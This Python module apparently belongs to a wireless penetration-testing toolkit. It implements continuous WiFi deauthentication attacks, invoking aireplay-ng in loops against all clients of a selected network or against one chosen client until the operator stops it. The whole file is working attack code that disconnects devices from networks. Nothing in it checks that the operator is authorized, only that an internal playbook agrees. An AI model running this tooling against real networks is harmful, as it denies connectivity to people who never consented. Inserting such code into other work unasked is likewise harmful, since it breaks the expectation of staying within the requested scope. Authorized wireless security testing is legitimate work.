"""Deauthentication attack service functions."""

from __future__ import annotations

import subprocess
import time

from rich import box
from rich.prompt import Confirm, Prompt
from rich.table import Table

from app.ui import BORDER_STYLE, render_playbook_panel
from app.ui.components import literal, safe
from app.services.runtime_helpers import require_selected_network
from attacks.commands import aireplay_deauth
from wifi.playbook import recommend_assessment


def _run_deauth_command(app, argv: list[str]) -> bool:
    """Run one aireplay-ng burst and report whether the tool actually succeeded."""
    runner = getattr(app, "command_runner", None)
    try:
        if runner is not None:
            result = runner.run(
                argv,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=30,
            )
            ok = getattr(result, "ok", None)
            if ok is None:
                ok = getattr(result, "returncode", 1) == 0
            return bool(ok)
        completed = subprocess.run(
            argv,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=30,
            check=False,
        )
        return completed.returncode == 0
    except (OSError, subprocess.SubprocessError) as exc:
        app.logger.error(f"Deauthentication command failed: {exc}")
        return False


def _lock_target_channel(app, network) -> bool:
    """Move the radio onto the target channel before sending deauth frames."""
    channel = int(network.get("channel") or 0)
    if channel <= 0:
        app.console.print("[bold red]Target channel is unknown. Scan the network again before deauth.[/]")
        return False
    result = app.command_runner.set_wireless_channel(app.interface_name, channel)
    if result is not None and not getattr(result, "ok", True):
        app.console.print(
            f"[bold red]Could not lock {app.interface_name} to channel {channel}; deauth aborted.[/]"
        )
        app.logger.error("Deauth channel lock failed on channel %s", channel)
        return False
    return True


def _confirm_deauth_playbook(app, network) -> bool:
    playbook = recommend_assessment(network)
    if not playbook.skip_deauth:
        return True
    render_playbook_panel(app.console, playbook)
    return Confirm.ask("Playbook skipped deauth for this target. Continue anyway?", default=False)


def run_deauth_all_clients(app) -> None:
    """Deauthenticate all clients connected to the selected network."""
    record = require_selected_network(app)
    if not record:
        return
    bssid, network = record
    if not _confirm_deauth_playbook(app, network):
        return
    clients = list(network.get("clients") or [])
    if not clients:
        app.console.print("[bold yellow]No clients connected to this network.[/]")
        return
    if not _lock_target_channel(app, network):
        return

    app.console.print(
        f"[bold yellow]Starting deauthentication attack on all clients of "
        f"{safe(network['ssid'])}...[/]"
    )
    app.console.print("[warning]This attack continues until you press Ctrl+C to stop it.[/]")
    start_time = time.time()
    round_count = 0

    try:
        while True:
            round_count += 1
            elapsed = int(time.time() - start_time)
            minutes = elapsed // 60
            seconds = elapsed % 60
            duration = f"{minutes:02d}:{seconds:02d}"
            app.console.print(f"\n[bold yellow]--- Round {round_count} | Duration: {duration} ---[/]")
            app.console.print(
                f"[bold cyan]Broadcasting deauth to all clients on {safe(network['ssid'])}...[/]"
            )
            failures = 0
            if not _run_deauth_command(app, aireplay_deauth(app.interface_name, bssid=bssid, count=2)):
                failures += 1
            app.console.print(f"[bold green]Targeting individual clients ({len(clients)}):[/]")
            for i, client in enumerate(clients, 1):
                ok = _run_deauth_command(
                    app,
                    aireplay_deauth(app.interface_name, bssid=bssid, count=2, client=client),
                )
                if not ok:
                    failures += 1
                    app.console.print(
                        f"  [red]{i}/{len(clients)}[/] - Deauth failed for client: [cyan]{safe(client)}[/]"
                    )
                else:
                    app.console.print(
                        f"  [green]{i}/{len(clients)}[/] - Deauth sent to client: [cyan]{safe(client)}[/]"
                    )
                time.sleep(0.1)
            if failures:
                app.console.print(
                    f"[bold red]Round {round_count}: {failures} of {len(clients) + 1} transmissions failed.[/]"
                )
                app.logger.warning("Deauth round %s had %s failures", round_count, failures)
            else:
                app.console.print(f"[bold yellow]Round {round_count} complete - {len(clients)} clients targeted[/]")
            app.console.print("[bold red]Press Ctrl+C to stop the attack[/]")
            time.sleep(1.5)
    except KeyboardInterrupt:
        app.console.print("\n[bold green]Deauthentication attack stopped by user![/]")
        app.logger.info(f"Deauthentication attack stopped after {round_count} rounds")
    except Exception as exc:
        app.console.print(f"\n[bold red]Error during deauthentication: {str(exc)}[/]")
        app.logger.error(f"Error during deauthentication: {str(exc)}")


def run_deauth_single_client(app) -> None:
    """Deauthenticate a specific client connected to the selected network."""
    record = require_selected_network(app)
    if not record:
        return
    bssid, network = record
    if not _confirm_deauth_playbook(app, network):
        return
    clients = list(network.get("clients") or [])
    if not clients:
        app.console.print("[bold yellow]No clients connected to this network.[/]")
        return

    app.console.print(f"\n[bold yellow]Clients connected to {safe(network['ssid'])}:[/]")
    client_table = Table(show_header=True, header_style="bold magenta", box=box.MINIMAL, border_style=BORDER_STYLE)
    client_table.add_column("ID", style="cyan", justify="center")
    client_table.add_column("MAC Address", style="green")
    for idx, client in enumerate(clients, 1):
        client_table.add_row(str(idx), literal(client))
    app.console.print(client_table)

    choice = Prompt.ask(
        "Select client ID to deauthenticate (0 to cancel)",
        choices=["0"] + [str(i) for i in range(1, len(clients) + 1)],
    )
    if choice == "0":
        return
    selected_client = clients[int(choice) - 1]
    if not _lock_target_channel(app, network):
        return
    start_time = time.time()
    packet_count = 0

    app.console.print(
        f"\n[bold yellow]Starting targeted deauthentication attack against client: "
        f"{safe(selected_client)}[/]"
    )
    app.console.print("[warning]This attack continues until you press Ctrl+C to stop it.[/]")
    try:
        while True:
            packet_count += 2
            elapsed = int(time.time() - start_time)
            minutes = elapsed // 60
            seconds = elapsed % 60
            duration = f"{minutes:02d}:{seconds:02d}"
            if not _run_deauth_command(
                app,
                aireplay_deauth(app.interface_name, bssid=bssid, count=2, client=selected_client),
            ):
                app.console.print("\n[bold red]aireplay-ng did not confirm the deauth burst; stopping.[/]")
                app.logger.error("Targeted deauth stopped after a failed aireplay-ng run")
                break
            if packet_count < 10:
                status = "[yellow]Starting attack[/]"
            elif packet_count < 50:
                status = "[green]Attack in progress[/]"
            else:
                status = "[bold green]Attack effective[/]"
            app.console.print(
                f"\r[cyan]Client: {selected_client}[/] | [green]Network: {network['ssid']}[/] | {status} | "
                f"[blue]Packets: {packet_count}[/] | [red]Duration: {duration}[/] [bold red](Ctrl+C to stop)[/]",
                end="",
            )
            time.sleep(1.0)
    except KeyboardInterrupt:
        app.console.print("\n\n[bold green]Targeted deauthentication attack stopped by user![/]")
        app.logger.info(f"Targeted deauthentication attack against {selected_client} stopped after {packet_count} packets")
    except Exception as exc:
        app.console.print(f"\n\n[bold red]Error during deauthentication: {str(exc)}[/]")
        app.logger.error(f"Error during deauthentication: {str(exc)}")
